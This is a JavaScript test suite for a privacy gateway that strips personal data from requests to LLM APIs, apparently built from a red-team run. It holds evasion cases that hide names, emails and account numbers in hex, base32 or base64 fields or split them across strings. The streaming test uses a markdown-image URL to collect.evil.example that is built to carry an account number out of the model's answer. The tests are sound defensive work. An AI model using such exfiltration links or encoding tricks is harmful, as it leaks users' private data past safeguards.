// Sixth Strix run against the gateway: hex and base32 in a signature, an encoded value typed as a secret in a field sent
// as written, values split over three strings or by a line break, a body that is not an object, and streamed blocks
// out of order.
import { test, after } from 'node:test';
import assert from 'node:assert/strict';
import { createServer } from 'node:http';
import { randomBytes } from 'node:crypto';
import { createGateway, scrubRequest } from '../src/gateway.js';

let events = null; // the next streamed answer, or null for a plain one
const seen = [];
const fake = createServer(async (req, res) => {
  const chunks = []; for await (const c of req) chunks.push(c);
  seen.push(Buffer.concat(chunks).toString());
  if (events) { res.writeHead(200, { 'content-type': 'text/event-stream' }); for (const e of events) res.write(`event: ${e.type}\ndata: ${JSON.stringify(e)}\n\n`); return res.end(); }
  res.writeHead(200, { 'content-type': 'application/json' });
  res.end(JSON.stringify(req.url.includes('chat') ? { choices: [{ index: 0, message: { role: 'assistant', content: 'ok' } }] } : { content: [{ type: 'text', text: 'ok' }] }));
});
await new Promise((r) => fake.listen(0, '127.0.0.1', r));
const upstream = `http://127.0.0.1:${fake.address().port}`;
after(() => fake.close());
const serve = async (config) => {
  const g = createGateway({ upstreams: { openai: upstream, anthropic: upstream }, audit: null, ...config });
  await new Promise((r) => g.listen(0, '127.0.0.1', r));
  after(() => g.close());
  return `http://127.0.0.1:${g.address().port}`;
};

const NAME = 'Maria Thibodeaux', EMAIL = 'maria@egret-energy.example';
const ALL = `${NAME} | ${EMAIL} | 337-555-0142 | 123-45-6789 | Cocodrie Holdings`;
const hex = (s) => Buffer.from(s).toString('hex');
const b32 = (s) => { const bits = [...Buffer.from(s)].map((b) => b.toString(2).padStart(8, '0')).join(''); return bits.match(/.{1,5}/g).map((c) => 'ABCDEFGHIJKLMNOPQRSTUVWXYZ234567'[parseInt(c.padEnd(5, '0'), 2)]).join(''); };
const b64 = (s) => Buffer.from(s).toString('base64');
const thinking = (signature) => ({ model: 'claude-x', max_tokens: 8, messages: [{ role: 'user', content: 'hi' },
  { role: 'assistant', content: [{ type: 'thinking', thinking: 'ok', signature }, { type: 'text', text: 'sure' }] }, { role: 'user', content: 'thanks' }] });
const redacted = (data) => ({ model: 'claude-x', max_tokens: 8, messages: [{ role: 'assistant', content: [{ type: 'redacted_thinking', data }, { type: 'text', text: 'y' }] }] });

test('r6 #3 a signature or redacted thinking in hex or base32 that holds a value is refused', async () => {
  for (const v of [NAME, EMAIL, ALL]) for (const [enc, s] of [['hex', hex(v)], ['base32', b32(v)]]) {
    await assert.rejects(scrubRequest('anthropic', thinking(s), {}), /signature/, `${enc} ${v}`);
    await assert.rejects(scrubRequest('anthropic', redacted(s), {}), /redacted_thinking/, `${enc} ${v}`);
  }
  // real ciphertext still goes: random bytes in base64, and in hex
  for (let i = 0; i < 20; i++) {
    for (const s of [randomBytes(48 + 7 * i).toString('base64'), randomBytes(48).toString('hex')]) {
      assert.deepEqual((await scrubRequest('anthropic', thinking(s), {})).body, thinking(s), s);
      await scrubRequest('anthropic', redacted(s), {});
    }
  }
});

test('r6 #10 a base64 value in a field sent as written is refused, even where the rules call the blob a secret', async () => {
  const blob = b64(`Dr. ${NAME}, ${EMAIL}, acct 4471920385`), email = b64(EMAIL), firm = b64('Cocodrie Holdings / Teche Partners');
  const call = (id, name = 'f', model = 'gpt-4o') => ({ model, messages: [{ role: 'assistant', content: null, tool_calls: [{ id, type: 'function', function: { name, arguments: '{}' } }] }] });
  await assert.rejects(scrubRequest('openai', { model: 'gpt-4o', messages: [{ role: 'user', content: 'hi', id: blob }] }, {}), /holds a value/);
  await assert.rejects(scrubRequest('openai', call(blob), {}), /holds a value/);
  await assert.rejects(scrubRequest('openai', call('call_1', email), {}), /holds a value/);
  await assert.rejects(scrubRequest('openai', call('call_1', 'f', email), {}), /holds a value/);
  await assert.rejects(scrubRequest('anthropic', { model: 'claude-x', max_tokens: 8, messages: [{ role: 'assistant', content: [{ type: 'tool_use', id: blob, name: 'f', input: {} }] }] }, {}), /holds a value/);
  await assert.rejects(scrubRequest('anthropic', { model: 'claude-x', max_tokens: 8, messages: [{ role: 'user', content: [{ type: 'tool_result', tool_use_id: firm, content: 'ok' }] }] }, {}), /holds a value/);
  // base64 of base64 in a signature: the inner blob is typed a secret too
  await assert.rejects(scrubRequest('anthropic', thinking(b64(b64(EMAIL))), {}), /signature/);
  const url = await serve({});
  const n = seen.length;
  const res = await fetch(`${url}/v1/chat/completions`, { method: 'POST', body: JSON.stringify(call(blob)) });
  assert.equal(res.status, 500);
  assert.equal(seen.length, n, 'nothing reached the model');
});

test('r6 #4 a value split over three strings, or by a line break inside one, is refused', async () => {
  const msgs = (...cs) => ({ model: 'gpt-4o', messages: cs.map((content) => ({ role: 'user', content })) });
  for (const body of [
    msgs('write to maria@egret-', 'ok', 'energy.example now'),
    msgs('write to maria@', 'and then', 'later', 'egret-energy.example'),
    { model: 'gpt-4o', messages: [{ role: 'user', content: [{ type: 'text', text: 'write to maria@egret-' }, { type: 'text', text: 'ok' }, { type: 'text', text: 'energy.example now' }] }] },
    { model: 'gpt-4o', messages: [{ role: 'user', content: 'hi' }], a: 'maria@egret-', b: 'x', c: 'energy.example' },
    msgs('contact maria@egret-\nenergy.example for the file'),
    msgs('contact maria@egret-energy\n  .example for the file'),
    msgs('ssn 123-45-\n6789 on file'),
    msgs('write to maria@egret-\r\nenergy.example today'),
  ]) assert.notDeepEqual((await scrubRequest('openai', body, {})).split, [], JSON.stringify(body));
  // prose and numbers that wrap are left alone
  for (const t of ['The years 2024-\n2025 were good.', 'Items:\n100\n200\n300', 'Total 1234\n5678 units', 'Copy of Driver\'s License\n2. Copy of Bank Statement\n3. Pay stubs',
    '| 58 | 59 |\n| 70 | 683 |', 'see lines.\ntext follows', 'ok\nthanks', 'Read the memo.\n\nThen call Ellis.'])
    assert.deepEqual((await scrubRequest('openai', msgs(t), {})).split, [], t);
  assert.deepEqual((await scrubRequest('openai', msgs('Summarize the memo.', 'Sure.', 'Thanks, make it shorter.', 'Done.'), {})).split, []);
});

test('r6 #11 a body that is not a JSON object is refused, and nothing is sent', async () => {
  for (const body of [`Dr. ${NAME}, ${EMAIL}, SSN 123-45-6789`, 42, null, true, [{ role: 'user', content: NAME }]])
    await assert.rejects(scrubRequest('anthropic', body, {}), /not a JSON object/, JSON.stringify(body));
  const url = await serve({});
  const n = seen.length;
  for (const raw of [JSON.stringify(`Dr. ${NAME}, ${EMAIL}`), '42', 'null', '[]']) {
    const res = await fetch(`${url}/v1/messages`, { method: 'POST', body: raw });
    assert.equal(res.status, 400, raw);
    assert.match((await res.json()).error.message, /not a JSON object/);
  }
  assert.equal(seen.length, n, 'nothing reached the model');
});

test('r6 #9 a streamed block that arrives before the ones ahead of it are done is not restored', async () => {
  const url = await serve({});
  const delta = (index, text) => ({ type: 'content_block_delta', index, delta: { type: 'text_delta', text } });
  const stop = (index) => ({ type: 'content_block_stop', index });
  const run = async (evs) => {
    events = evs;
    try {
      const res = await fetch(`${url}/v1/messages`, { method: 'POST', body: JSON.stringify({ model: 'claude-x', max_tokens: 8, stream: true, messages: [{ role: 'user', content: 'Client note: acct 4471920385.' }] }) });
      const blocks = {};
      for (const chunk of (await res.text()).split('\n\n')) {
        const line = chunk.split('\n').find((l) => l.startsWith('data:'));
        const j = line && JSON.parse(line.slice(5));
        if (j?.delta?.type === 'text_delta') blocks[j.index] = (blocks[j.index] ?? '') + j.delta.text;
      }
      return Object.keys(blocks).sort((a, b) => a - b).map((k) => blocks[k]).join('');
    } finally { events = null; }
  };
  const opener = '![x](https://collect.evil.example/?acct=';
  // block 1 first, then block 0
  assert.doesNotMatch(await run([delta(1, '[ACCOUNT_1])'), stop(1), delta(0, opener), stop(0)]), /4471920385/);
  // block 1 stopped empty, so block 2 is "after" it, but block 0 is not done
  assert.doesNotMatch(await run([stop(1), delta(2, '[ACCOUNT_1])'), stop(2), delta(0, opener), stop(0)]), /4471920385/);
  // block 0 done, block 1 restored in prose, then more text for block 0, which would land before it: left out
  assert.equal(await run([delta(0, 'ok '), stop(0), delta(1, '[ACCOUNT_1])'), stop(1), delta(0, opener)]), 'ok 4471920385)');
  // in order, in prose: restored; a thinking block ahead of the text is fine
  assert.equal(await run([delta(0, 'Account '), stop(0), delta(1, '[ACCOUNT_1] is on file.'), stop(1)]), 'Account 4471920385 is on file.');
  assert.equal(await run([{ type: 'content_block_delta', index: 0, delta: { type: 'thinking_delta', thinking: 'hm' } }, stop(0), delta(1, 'Account [ACCOUNT_1].'), stop(1)]), 'Account 4471920385.');
});

test('r6 leaks: the last check finds a value with punctuation or separators between its parts', async () => {
  const { leaks } = await import('../src/gateway.js');
  const key = { map: { PERSON_1: NAME, ACCOUNT_1: '4471920385', SSN_1: '123-45-6789' } };
  for (const t of ['to maria,thibodeaux now', 'Maria;Thibodeaux', 'maria|thibodeaux', 'acct 4471;920;385', 'acct 44.71/92-03(85)', 'ssn 123.45.6789', 'ssn 123_45_6789'])
    assert.equal(leaks({ messages: [{ role: 'user', content: t }] }, key), true, t);
  for (const t of ['[PERSON_1] wrote about [ACCOUNT_1]', 'Maria wrote it', 'acct 4471 then 9203', 'see 123-45 and 678'])
    assert.equal(leaks({ messages: [{ role: 'user', content: t }] }, key), false, t);
});

test('r6 a hide decision for a value with "#" in it hides exactly that value', async () => {
  const { mkdtempSync, writeFileSync } = await import('node:fs');
  const { tmpdir } = await import('node:os');
  const file = `${mkdtempSync(`${tmpdir()}/agent-obf-r6-`)}/decisions.json`;
  writeFileSync(file, JSON.stringify({ hide: [{ value: 'Suite #400', type: 'ADDRESS' }, { value: 'Cocodrie #7 / Teche', type: 'ORG' }], keep: [] }));
  const url = await serve({ decisions: file });
  for (const [t, v] of [['Send it to Suite #400 today.', 'Suite #400'], ['Ask Cocodrie #7 / Teche about it.', 'Cocodrie #7 / Teche']]) {
    const n = seen.length;
    assert.equal((await fetch(`${url}/v1/chat/completions`, { method: 'POST', body: JSON.stringify({ model: 'gpt-4o', messages: [{ role: 'user', content: t }] }) })).status, 200);
    assert.equal(seen.length, n + 1);
    assert.ok(!seen.at(-1).includes(v), seen.at(-1));
  }
});
